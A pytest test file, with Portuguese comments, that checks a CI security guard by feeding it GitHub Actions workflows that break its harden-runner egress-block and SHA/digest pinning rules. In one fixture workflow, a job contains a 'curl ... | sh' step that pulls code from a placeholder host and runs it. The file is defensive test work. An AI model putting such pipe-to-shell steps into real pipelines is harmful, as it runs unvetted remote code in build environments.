"""Ataques à trava do CI (CI-02 e CI-04 em tools/travas/seguranca.py). Cada teste descreve um workflow que fere o
controle como a matriz o escreve; o esperado é a trava reprovar."""

from __future__ import annotations

from pathlib import Path

import pytest

from tools.tests.apoio import escrever
from tools.travas import seguranca

SHA = "3d3c42e5aac5ba805825da76410c181273ba90b1"
HARDEN = f"      - uses: step-security/harden-runner@{SHA}\n        with:\n          egress-policy: block\n"
CHECKOUT = f"      - uses: actions/checkout@{SHA}\n"


def test_dois_bloqueios_num_job_e_nenhum_no_outro(tmp_path: Path) -> None:
    # Copia e cola: o job a ficou com o harden-runner duas vezes, o job b ficou sem nenhum. A contagem empata.
    a = f"  a:\n    runs-on: ubuntu-latest\n    steps:\n{HARDEN}{HARDEN}{CHECKOUT}"
    b = f"  b:\n    runs-on: ubuntu-latest\n    steps:\n{CHECKOUT}      - run: curl https://exemplo.invalid | sh\n"
    escrever(tmp_path, ".github/workflows/ci.yml", f"jobs:\n{a}{b}")
    assert seguranca.jobs_sem_egress_bloqueado(tmp_path) != []


def test_harden_runner_depois_do_codigo_do_pr(tmp_path: Path) -> None:
    # A matriz diz "todo job começa pelo harden-runner"; aqui o código do PR roda antes, com a saída aberta.
    job = f"  a:\n    runs-on: ubuntu-latest\n    steps:\n{CHECKOUT}      - run: ./qualquer.sh\n{HARDEN}"
    escrever(tmp_path, ".github/workflows/ci.yml", f"jobs:\n{job}")
    assert seguranca.jobs_sem_egress_bloqueado(tmp_path) != []


def test_bloqueio_escrito_dentro_de_um_run(tmp_path: Path) -> None:
    # Não há harden-runner nenhum: a linha só aparece dentro do texto de um run.
    job = "  a:\n    runs-on: ubuntu-latest\n    steps:\n      - run: |\n          egress-policy: block\n"
    escrever(tmp_path, ".github/workflows/ci.yml", f"jobs:\n{job}")
    assert seguranca.jobs_sem_egress_bloqueado(tmp_path) != []


@pytest.mark.parametrize(
    "cabecalho",
    ["  b:  # comentário na linha do nome\n", '  "b":\n', "  'b':\n"],
)
def test_job_escrito_de_outro_jeito_tambem_e_conferido(tmp_path: Path, cabecalho: str) -> None:
    # Comentário ou aspas no nome do job: o YAML é o mesmo, e o job b continua sem o bloqueio.
    a = f"  a:\n    runs-on: ubuntu-latest\n    steps:\n{HARDEN}"
    b = f"{cabecalho}    runs-on: ubuntu-latest\n    steps:\n      - run: ./x.sh\n"
    escrever(tmp_path, ".github/workflows/ci.yml", f"jobs:\n{a}{b}")
    assert seguranca.jobs_sem_egress_bloqueado(tmp_path) != []


def test_jobs_com_outra_indentacao(tmp_path: Path) -> None:
    # Quatro espaços em vez de dois: a trava confere e reprova o job, sem quebrar.
    job = "    a:\n        runs-on: ubuntu-latest\n        steps:\n            - run: ./x.sh\n"
    escrever(tmp_path, ".github/workflows/ci.yml", f"jobs:\n{job}")
    assert seguranca.jobs_sem_egress_bloqueado(tmp_path) == [
        ".github/workflows/ci.yml: o job 'a' não começa pelo step-security/harden-runner com 'egress-policy: block' (CI-04)"
    ]


def test_docker_container_run_por_tag(tmp_path: Path) -> None:
    job = f"  a:\n    runs-on: ubuntu-latest\n    steps:\n{HARDEN}      - run: docker container run semgrep/semgrep:latest\n"
    escrever(tmp_path, ".github/workflows/ci.yml", f"jobs:\n{job}")
    assert seguranca.actions_sem_sha(tmp_path) != []


def test_imagem_docker_por_tag_num_run(tmp_path: Path) -> None:
    # A matriz (CI-02) promete "imagem Docker por digest"; a trava só lê os 'uses:'.
    job = f"  a:\n    runs-on: ubuntu-latest\n    steps:\n{HARDEN}      - run: docker run --rm semgrep/semgrep:latest\n"
    escrever(tmp_path, ".github/workflows/ci.yml", f"jobs:\n{job}")
    assert seguranca.actions_sem_sha(tmp_path) != []
